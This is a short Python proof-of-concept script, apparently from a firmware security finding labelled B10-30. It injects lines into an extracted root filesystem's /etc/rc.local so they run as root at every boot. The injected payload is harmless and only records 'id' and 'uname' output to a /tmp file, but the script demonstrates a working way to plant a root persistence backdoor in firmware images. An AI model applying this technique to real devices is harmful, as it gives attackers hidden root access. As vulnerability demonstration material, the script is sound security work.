#!/usr/bin/env python3
"""plant_backdoor.py <extracted-rootfs>/etc/rc.local

Appends three lines to the vendor /etc/rc.local (executed as root by /etc/init.d/done at the end of every
boot).  Everything else in the rootfs is left untouched.
"""
import sys
from pathlib import Path

p = Path(sys.argv[1])
orig = p.read_bytes()
assert b'B10-30' not in orig and b'\nexit 0' in orig
add = (b"# B10-30 PoC backdoor: this line was planted by the attacker-controlled firmware image.\n"
       b"# It runs as root because /etc/init.d/done executes \"sh /etc/rc.local\" at the end of every boot.\n"
       b"id > /tmp/B10-30_POC_BACKDOOR_RAN; uname -a >> /tmp/B10-30_POC_BACKDOOR_RAN\n")
i = orig.rindex(b'\nexit 0')
p.write_bytes(orig[:i + 1] + add + orig[i + 1:])
print('rc.local: %d -> %d bytes' % (len(orig), len(orig) + len(add)))
